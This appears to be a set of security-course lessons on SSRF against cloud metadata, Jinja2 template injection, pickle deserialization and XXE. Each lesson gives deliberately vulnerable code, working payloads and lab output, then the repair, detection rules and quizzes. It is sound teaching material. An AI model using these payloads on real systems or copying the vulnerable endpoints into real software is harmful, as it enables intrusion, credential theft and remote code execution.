@@ web-ssrf | SSRF and the cloud metadata service | 16
You have met [[SSRF]] once already, in the CSRF lesson. This time you go all the way: from a harmless-looking "fetch this link" feature to the keys of a whole cloud account.

## The problem, and why it matters

A server that fetches a URL on your behalf sits in a trusted place. Your laptop cannot reach the company's internal admin panel, its databases, or the tiny service every cloud machine uses to learn its own settings. **The server can.** [[SSRF]] turns the server into your messenger inside that trusted network.

:::incident Capital One, 2019
A misconfigured firewall let an attacker reach a web application firewall that could fetch URLs. They pointed it at `http://169.254.169.254/`, the address where an AWS machine reads its own instance metadata, and asked for the role credentials kept there. With those keys they listed and copied storage buckets holding about 106 million credit applications. The settlement ran to many millions of dollars. The bug was not exotic. It was SSRF against a service that trusted anyone who could reach it.
:::

## How it works inside

Every request has a destination the server chooses from your input. The danger is the addresses only the server can reach:

```text The three private destinations
http://127.0.0.1:8080/        a tool on the server itself ("only local callers")
http://10.0.0.12:9200/        an internal database with no login
http://169.254.169.254/...    the cloud metadata service: settings and keys
```

That last address is a **link-local** address. It is not routed on the internet; it answers only from the machine itself. In the first version of AWS's service (IMDSv1), anything that could make an HTTP request from the machine could read the role's temporary keys. That is exactly the power SSRF hands over.

## The vulnerable code, line by line

```python A preview feature that fetches any URL
@app.route("/preview")
def preview():
    url = request.args.get("url", "")   # 1. attacker controls the whole URL
    r = requests.get(url, timeout=3)     # 2. the server fetches it, from inside
    return r.text[:400]                  # 3. and hands back what it saw
```

1. `url` is a plain string from the query. Nothing limits where it points.
2. The request leaves the server, so it carries the server's network position and any trust that comes with it.
3. The answer is returned to the attacker, so this is not even blind.

## Walkthrough on our toy target

The lab target has this feature. Next to it runs a stand-in for the metadata service on `127.0.0.1:8099`, holding fake keys. From outside, the attacker only sees the preview box. They type the metadata URL:

```text Request, then the real response from our lab
GET /preview?url=http://127.0.0.1:8099/latest/meta-data/iam/security-credentials/webapp

{"AccessKeyId":"AKIAEXAMPLE","SecretAccessKey":"wJalr-EXAMPLE","Token":"FwoGEXAMPLE"}
```

The keys are fake, but the shape is real. With genuine ones, the attacker now acts as the server's cloud role. Notice they never touched the metadata service directly. The vulnerable server reached it for them.

## Root cause and the repair

The root cause is simple: **the destination is chosen by untrusted input and reaches a trusted network.** Fix it at that join.

```python Resolve, check the real address, then pin it
import ipaddress, socket
ALLOWED_HOSTS = {"images.partner.example"}

def safe_fetch(url):
    u = urlparse(url)
    if u.scheme != "https" or u.hostname not in ALLOWED_HOSTS:
        raise ValueError("host not allowed")
    ip = socket.gethostbyname(u.hostname)            # resolve once
    if ipaddress.ip_address(ip).is_private:          # refuse private ranges
        raise ValueError("private address")
    return requests.get(url, timeout=3)              # connect; re-check on redirect
```

Why it works: an allow-list of hosts is small and knowable, and resolving the name yourself stops a name that points to a good address during the check and a bad one a moment later ([[dns]] rebinding). The strongest control is upstream: **take an id from a list, not a URL, when you can**, and block the server from reaching internal ranges at the network level. On AWS, require IMDSv2, which needs a token the fetch cannot easily obtain.

:::fix The layers, in order
1. No free-form URLs. Accept a choice from a list and build the URL yourself.
2. If URLs are unavoidable: allow-list of hosts, `https` only, refuse private and link-local ranges, re-check after every redirect.
3. Network egress rules: the app server may not open connections to `169.254.169.254`, `10/8`, `172.16/12`, `192.168/16` or `127/8`.
4. Cloud: IMDSv2, and give the role the fewest rights it can do its job with.
:::

## Detection

SSRF shows up as outbound requests from a server to places it has no business reaching.

```text What the logs show
- the app's outbound log: a request to 169.254.169.254 or an RFC1918 address
- the metadata service: a token-less IMDSv1 read, right after user input
- a sudden fetch of an internal hostname that only staff use
```

```yaml A Sigma-style rule (idea)
title: App server reaches cloud metadata IP
detection:
  conn:
    src_role: 'web-app'
    dest_ip: '169.254.169.254'
  condition: conn
level: high
```

:::weak
Blocks that only check the text `localhost` or `127.0.0.1` miss `http://127.1`, `http://0`, `http://[::1]`, decimal (`http://2130706433`), a redirect from an allowed host, and a name the attacker controls that resolves to a private address. Filtering strings is a game you lose; resolve and check the real address instead.
:::

:::detect
A request whose "URL" parameter contains an IP address, especially a private or link-local one, is worth an alert on its own. Legitimate features almost always use names, not raw IPs.
:::

{{lab:web-server}}

```quiz
Q: Why is 169.254.169.254 the classic SSRF target in the cloud?
- [ ] It is a public DNS server
- [x] It is the link-local metadata service, reachable only from the machine, and it can hand out role credentials
- [ ] It is where databases always live
- [ ] It is the address of the load balancer
> It answers only from the machine itself, so SSRF is often the only way to reach it from outside.

Q: A filter rejects any URL containing "127.0.0.1". Is the SSRF fixed?
- [ ] Yes, local addresses are blocked
- [x] No, there are many other ways to write a local or private address, and a name can resolve to one
- [ ] Yes, as long as HTTPS is used
- [ ] Only if the filter is case-insensitive
> http://127.1, http://2130706433, http://[::1], or a hostname you control all get past a string check.

Q: Which single change removes the most SSRF risk?
- [ ] Making the fetch faster
- [x] Taking an id from a fixed list instead of a URL from the user
- [ ] Logging the URL
- [ ] Using a bigger timeout
> If the user never supplies a destination, there is nothing to point inward.

Q: Why resolve the hostname yourself and connect to that IP?
- [ ] It is faster
- [x] To stop the name resolving to a safe address during the check and a private one when the real request is made
- [ ] To avoid using HTTPS
- [ ] Because requests cannot follow redirects
> That time-of-check to time-of-use gap is DNS rebinding. Pinning the resolved IP closes it.

Q: IMDSv2 helps against SSRF because it:
- [ ] Encrypts the metadata
- [x] Requires a token obtained with a PUT request and a hop limit, which a simple GET-based SSRF cannot get
- [ ] Moves the service to a public address
- [ ] Disables the metadata service
> The extra step and the low hop limit break the plain "fetch this URL" attack.
```

:::challenge
The toy target also runs an internal-only admin page on `127.0.0.1:8080/flush`. Using only the preview feature, reach it and describe what an attacker could do. Then add the network-level egress rule that would have stopped both this and the metadata read, and explain why the application-level allow-list alone was not enough.
:::

:::sources Prerequisites and sources
Prerequisites: [CSRF and SSRF](#l-web-csrf), [DNS, HTTP and TLS](#l-net-web). About 90 minutes with the lab. Sources to open: OWASP SSRF Prevention Cheat Sheet, PortSwigger Web Security Academy (SSRF), the AWS IMDSv2 documentation, and the public write-ups of the Capital One incident. Verify the metadata paths and IMDSv2 steps against current AWS docs before relying on them.
:::

@@ web-ssti | Server-side template injection | 15
Template engines build HTML by putting values into a page. [[SSTI]] happens when a visitor's text becomes part of the **template** itself, not just a value in it. On many engines that is a straight road to running commands on the server.

## The problem, and why it matters

Templates look harmless: `Hello {{ name }}`. The engine is a small language, though, and if you can write template code you can often reach the objects and functions the language exposes, which on Python's Jinja2 includes a path to the operating system. James Kettle's 2015 research "Server-Side Template Injection" showed the pattern across many engines and turned a display bug into remote code execution.

## How it works inside

The mistake is building the template by joining strings:

```text Value injection (safe) vs template injection (dangerous)
render("Hello {{ name }}", name=user)    name is data inside a fixed template
render("Hello " + user)                  user becomes part of the template text
```

In the first line the engine treats `user` as a value and escapes it. In the second, `{{ 7*7 }}` in `user` is parsed and evaluated, because it is now part of the template. From an expression you climb Python's object graph to reach `os`.

## The vulnerable code, line by line

```python Our toy target
@app.route("/hello")
def hello():
    name = request.args.get("name", "friend")      # 1. user input
    return Template("<h1>Hello " + name + "</h1>").render()   # 2. glued into the template
```

1. `name` is attacker-controlled.
2. It is concatenated into the template string before `Template(...)` parses it. Anything the engine understands in `name` now runs.

## Walkthrough on our toy target

The first probe tells you whether you have value injection or template injection. Type `{{7*7}}`:

```text The real response from our lab
GET /hello?name={{7*7}}      ->   <h1>Hello 49</h1>
```

`49` means the engine evaluated your text. That is the whole finding; everything after it is showing impact. On Jinja2 you reach a built-in and walk from it to `os`:

```text The request and the real response
GET /hello?name={{ cycler.__init__.__globals__.os.popen('id').read() }}

<h1>Hello uid=0(root) gid=0(root) groups=0(root)
</h1>
```

The server ran `id`. In a report you would stop at a harmless command like this. You never need to go further to prove remote code execution.

## Root cause and the repair

Root cause: **untrusted text reached the template compiler.** The fix is to keep user data as a value, always.

```python Pass data as a variable into a fixed template
return render_template_string("<h1>Hello {{ name }}</h1>", name=name)
# better: keep templates in files, and never build them from input at all
```

Why it works: `name` is now bound as a value, so the engine escapes it and never parses it as template code. The rule is the same one you learned for SQL and HTML: **the structure is fixed by the programmer; the data is passed separately.**

:::fix
- Never build a template by concatenating input. Keep templates as files or constants.
- Pass user data as named variables to the render call.
- If users must supply templates (a rare, real need), use a sandboxed engine with a strict allow-list, and expect to defend it hard. A sandbox is a weak last line, not the first.
:::

## Detection

```text What the logs show
- request parameters containing {{ }}, ${ }, <%= %>, #{ } or 7*7
- template-engine errors (TemplateSyntaxError) tied to user input
- a web process suddenly spawning /bin/sh, id, curl or python
```

```yaml Sigma-style idea
title: Template metacharacters in a request parameter
detection:
  sel:
    uri_query|contains:
      - '{{'
      - '${'
      - '<%='
  condition: sel
level: medium
```

:::weak
Blocking the string `{{` is not a fix. Engines accept `{%  %}`, attackers use string tricks to rebuild blocked words, and the same parameter may be rendered in a different engine elsewhere. The only reliable repair is to stop concatenating input into templates.
:::

```quiz
Q: What does a response of 49 to an input of {{7*7}} tell you?
- [ ] The server is slow
- [x] Your input was evaluated as template code, so you likely have SSTI
- [ ] The server escaped your input correctly
- [ ] Nothing useful
> A page that treated it as a value would show the literal characters {{7*7}}.

Q: Why does SSTI so often lead to running commands, unlike reflected XSS?
- [ ] Templates are written in C
- [x] The template language exposes server-side objects, and from them you can reach the operating system
- [ ] Browsers run templates
- [ ] It does not; SSTI is only a display bug
> XSS runs in the visitor's browser; SSTI runs in the engine on the server.

Q: What is the root-cause fix?
- [ ] Escaping the output
- [ ] Blocking the characters { and }
- [x] Passing user data as a value into a fixed template, never concatenating it into the template text
- [ ] Running the app as a non-root user
> Keeping structure and data separate is the same cure as for SQL injection.

Q: A site lets users design their own email templates. What is the safest approach?
- [ ] Trust them; they are customers
- [x] Use a sandboxed, minimal template language with an allow-list of variables, and treat the sandbox as fragile
- [ ] Allow full Jinja2 but block the word "os"
- [ ] Render the templates in the browser
> Real template-authoring features exist, but they need a purpose-built safe engine, not the full one.

Q: You find {{7*7}} returns 49 on a Twig-based PHP site. Does the Jinja2 payload work?
- [ ] Yes, payloads are the same everywhere
- [x] No, the probe is universal but the path to impact is engine-specific
- [ ] No, Twig has no SSTI
- [ ] Yes, because both are Python
> The {{7*7}} probe detects evaluation on many engines, but Twig, Jinja2, Freemarker and others each need their own expressions.
```

:::challenge
On the toy target, confirm the engine with `{{7*7}}`, then find a second expression (not the `cycler` one) that also runs `id`. Explain each step of the object walk in plain words, then write the one-line code change that closes the hole and show that your new payload no longer evaluates.
:::

:::sources Prerequisites and sources
Prerequisites: [Cross-site scripting](#l-web-xss), [Python for small jobs](#l-code-python). About 80 minutes. Sources: PortSwigger "Server-Side Template Injection" research and Academy labs, the Jinja2 documentation on sandboxing, and OWASP on SSTI. Payloads differ by engine and version, so test on your own target, not from memory.
:::

@@ web-deser | Insecure deserialization | 15
Serialization turns an object into bytes to store or send; deserialization turns the bytes back into an object. If those bytes came from a stranger and the format can rebuild **any** object, rebuilding it can run code.

## The problem, and why it matters

Some formats do more than carry data. Python's `pickle`, Java's native serialization, Ruby's Marshal and PHP's `unserialize` can reconstruct arbitrary objects and call methods while they do it. Hand such a format attacker-controlled bytes and you have handed over a program to run.

:::incident The 2015 Java deserialization wave
Researchers showed that many Java servers (WebLogic, WebSphere, JBoss, Jenkins and others) would deserialize data from the network, and that a library almost everyone shipped, Apache Commons Collections, contained objects that ran commands as they were rebuilt. One crafted blob sent to an open port gave remote code execution across a huge range of enterprise software. It reshaped how the industry treats serialized input.
:::

## How it works inside

A safe format like JSON describes only data: strings, numbers, lists, maps. A dangerous format describes **objects and how to rebuild them**. In Python, an object can define `__reduce__`, which says "to rebuild me, call this function with these arguments." The attacker makes the function `os.system` and the argument a command.

```text The pickle opcodes that do it (from our crafted payload)
28: STACK_GLOBAL          push the function  posix.system
30: SHORT_BINUNICODE 'id' push the argument  'id'
35: TUPLE1                make the argument tuple
37: REDUCE                call system('id')  <-- runs here, while loading
```

`REDUCE` is the moment of execution. No bug in your own code is needed; loading is the bug.

## The vulnerable code, line by line

```python Rebuilding an object from a cookie
@app.route("/load")
def load():
    blob = request.args.get("s", "")       # 1. attacker-controlled bytes
    obj = pickle.loads(base64.b64decode(blob))   # 2. pickle rebuilds and may run code
    return f"loaded: {obj}"
```

1. The blob is whatever the attacker sends.
2. `pickle.loads` honours `__reduce__`, so a crafted blob runs its command here, before you ever use `obj`.

## Walkthrough on our toy target

The attacker builds the payload with a tiny class and sends it:

```python Building the payload
class E:
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned.txt",))
blob = base64.b64encode(pickle.dumps(E())).decode()
```

```text The server's own file, after the request
$ cat /tmp/pwned.txt
uid=0(root) gid=0(root) groups=0(root)
```

The server ran the attacker's command while loading the object. The response was a 500 error, which did not matter: the damage happened during `loads`.

## Root cause and the repair

Root cause: **a code-capable format was used on untrusted data.** The repair is to change the format.

```python Use a data-only format
import json
data = json.loads(raw)          # builds only dicts, lists, strings, numbers
# if you must accept a serialized object, sign it and verify before loading:
if not hmac.compare_digest(sign(raw, key), supplied_mac):
    abort(400)
```

Why it works: JSON cannot describe "call this function," so there is nothing to execute. Where a rich format is genuinely required, a signature proves the bytes came from you and were not changed, so a stranger cannot supply their own.

:::fix
- Prefer JSON or another data-only format for anything crossing a trust boundary.
- Never `pickle.loads`, Java `readObject`, Ruby `Marshal.load` or PHP `unserialize` on user input.
- If a rich format is unavoidable: sign the data and verify the signature first, and restrict which classes may be rebuilt.
- Keep libraries patched; the dangerous "gadget" is often in a dependency, not your code.
:::

## Detection

```text What the logs show
- the pickle header bytes \x80 followed by a protocol number, or Java's AC ED 00 05
- deserialization errors (InvalidClassException, UnpicklingError) from user input
- a server process spawning a shell right after a request with a long opaque blob
```

```yaml Sigma-style idea
title: Java serialized object on the wire
detection:
  sel:
    payload|startswith: 'rO0AB'     # base64 of AC ED 00 05
  condition: sel
level: high
```

:::weak
Encrypting or base64-ing the blob changes nothing: the server still decodes and loads it. A blocklist of class names is bypassed as soon as a new gadget chain is found. Only changing the format, or verifying a signature before loading, actually helps.
:::

```quiz
Q: When does a malicious pickle run its command?
- [ ] When you print the object
- [x] During pickle.loads, as the object is rebuilt
- [ ] Only if you call a method on it
- [ ] When the response is sent
> The REDUCE opcode executes during loading, which is why even wrapping loads in a try/except does not help.

Q: Why is JSON a safe replacement for pickle at a trust boundary?
- [ ] It is encrypted
- [x] It can only describe data, not objects to construct or functions to call
- [ ] It is faster
- [ ] It is shorter
> There is no "rebuild this object" step, so there is nothing to hijack.

Q: The serialized blob is base64-encoded and sent in a cookie. Does encoding protect it?
- [ ] Yes, it is unreadable
- [x] No, the server decodes it and then deserializes it just the same
- [ ] Yes, if the cookie is HttpOnly
- [ ] Only without HTTPS
> Encoding is not a signature. The attacker encodes their payload the same way.

Q: You must accept a serialized object from a partner system. What is the best control?
- [ ] Trust it; it is a partner
- [x] Verify a message authentication code over the bytes before deserializing, and limit allowed classes
- [ ] Base64 it
- [ ] Deserialize it inside a try/except
> A MAC proves the bytes came from the partner and were not altered, so a stranger cannot inject their own object.

Q: The 2015 Java wave was mostly enabled by:
- [ ] A bug in the JVM
- [x] A gadget chain in a widely shipped library (Apache Commons Collections) that ran commands while being deserialized
- [ ] Weak passwords
- [ ] Missing HTTPS
> The dangerous object lived in a common dependency, so patching one app did not fix the class.
```

:::challenge
Write a pickle payload that, instead of running a command, changes a value the application trusts (for example a `role` field) and makes the app treat you as an administrator. Then convert the endpoint to JSON plus a signature and show that both your command payload and your role payload now fail.
:::

:::sources Prerequisites and sources
Prerequisites: [Reading code from source to sink](#l-code-reading), [Python for small jobs](#l-code-python). About 80 minutes. Sources: OWASP Deserialization Cheat Sheet, CWE-502, the Python `pickle` documentation's security warning, and the 2015 FoxGlove Security write-up on Java deserialization. Only ever craft payloads against your own systems.
:::

@@ web-xxe | XML external entities | 14
XML can define entities, which are shorthand that the parser expands. One kind, an **external** entity, tells the parser to go and fetch something. If a parser with that feature on reads XML from a stranger, the stranger can read files and make the server send requests.

## The problem, and why it matters

[[XXE]] rides on a feature of XML that most applications never need. Many parsers used to resolve external entities by default, so simply accepting an XML upload, a SAML login message, an office document or an API body could let an attacker read `/etc/passwd`, reach internal services, or exhaust the server. It was prominent enough to earn its own place (A4) in the OWASP Top 10 of 2017.

## How it works inside

```text An external entity points the parser at a file
<!DOCTYPE r [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>
<r>&x;</r>
```

When the parser expands `&x;`, it reads the file named in the entity and puts the contents in the document. Change the URL to `http://169.254.169.254/...` and XXE becomes SSRF. Point two entities at each other many times over and a few bytes expand to gigabytes (the "billion laughs" denial of service).

## The vulnerable code, line by line

```python A parser with entity resolution on
@app.route("/xml", methods=["POST"])
def xml():
    parser = etree.XMLParser(resolve_entities=True, no_network=False)  # 1. unsafe
    doc = etree.fromstring(request.data, parser)   # 2. parses attacker XML
    return "parsed: " + (doc.text or "")           # 3. and returns the expansion
```

1. `resolve_entities=True` with network access is the whole bug.
2. The attacker controls the XML, including any `<!DOCTYPE>` and entities.
3. The expanded text, including any file it read, comes back.

## Walkthrough on our toy target

A file `flag.txt` on the server holds `secret-internal-token-42`. The attacker posts XML whose entity points at it:

```text The request body and the real response
POST /xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///.../flag.txt">]>
<r>&x;</r>

parsed: secret-internal-token-42
```

The server read its own file and handed back the contents. Against a parser configured safely, the same request returns an empty element instead:

```text Safe parser (resolve_entities=False, no_network=True, load_dtd=False)
parsed text: None
```

## Root cause and the repair

Root cause: **the parser was allowed to follow entities to files and the network.** Turn that off.

```python Disable DTDs and entity resolution
parser = etree.XMLParser(resolve_entities=False, no_network=True, load_dtd=False)
doc = etree.fromstring(data, parser)
# in Java: factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)
```

Why it works: with document type definitions and external entities disabled, there is no mechanism to reach a file or a URL, and no entity to expand into a bomb. Almost no application needs these features; turning them off costs nothing.

:::fix
- Disable DTDs entirely where you can (`disallow-doctype-decl`), or at least external entities and external DTD loading.
- Use a parser configuration known to be safe for your language, not the default.
- Prefer JSON for new APIs; most XXE risk simply does not exist there.
- If you must process rich XML, do it in a sandbox with no file or network access.
:::

## Detection

```text What the logs show
- request bodies containing <!DOCTYPE or <!ENTITY, especially SYSTEM with file:// or http://
- the XML-parsing server making outbound requests, or reading unexpected files
- parser errors about entities or DTDs on user-supplied documents
```

```yaml Sigma-style idea
title: External entity declaration in an upload
detection:
  sel:
    body|contains:
      - '<!ENTITY'
      - 'SYSTEM "file:'
  condition: sel
level: high
```

:::weak
Allowing DTDs but "only trusted ones" is fragile; the safe default is to disallow document type declarations outright. Note that parsers for office formats, SVG and SAML are XML parsers too, so the same setting must be applied there, not only on the obvious `/xml` endpoint.
:::

```quiz
Q: What feature of XML does XXE abuse?
- [ ] Comments
- [x] External entities, which tell the parser to fetch a file or URL and expand it into the document
- [ ] Attributes
- [ ] Namespaces
> An external entity is a reference the parser resolves by reading an external resource.

Q: How can XXE become SSRF?
- [ ] It cannot
- [x] By pointing an entity at an internal URL such as the metadata service instead of a file
- [ ] By uploading a huge file
- [ ] By using JSON
> The parser will fetch http:// URLs just as readily as file:// ones when external entities are on.

Q: What is the safest repair?
- [ ] Removing the word ENTITY from input
- [x] Disabling DTDs (and external entity resolution) in the parser configuration
- [ ] Rejecting files over 1 MB
- [ ] Switching to HTTPS
> With document type declarations disallowed there is no entity to resolve.

Q: Why is XXE easy to miss in a code review?
- [ ] It needs a special compiler
- [x] The dangerous behaviour is a parser default, so the vulnerable code can look like an ordinary parse call
- [ ] It only affects old languages
- [ ] It requires admin rights
> Nothing in `etree.fromstring(data)` screams danger; the risk is in how the parser was built.

Q: A login system accepts SAML, which is signed XML. Is XXE a concern?
- [ ] No, signed XML is safe
- [x] Yes, the parser still expands entities before or regardless of signature checks unless it is configured not to
- [ ] No, SAML is not XML
- [ ] Only if the signature is invalid
> SAML, SVG and office documents are all XML; the parser hardening must be applied to each.
```

:::challenge
Point the toy target's XML entity at the fake metadata service from the SSRF lesson instead of a file, and retrieve the credentials through the XML endpoint. Then apply the safe parser settings and confirm both the file read and the SSRF-via-XXE stop working. Write one sentence on why an allow-list of hosts on the HTTP client would not have helped here.
:::

:::sources Prerequisites and sources
Prerequisites: [DNS, HTTP and TLS](#l-net-web), [Files and commands](#l-web-files). About 70 minutes. Sources: OWASP XXE Prevention Cheat Sheet, CWE-611, and the OWASP Top 10 2017 A4 entry. Safe-parser settings differ by language and library version; confirm yours against current docs.
:::
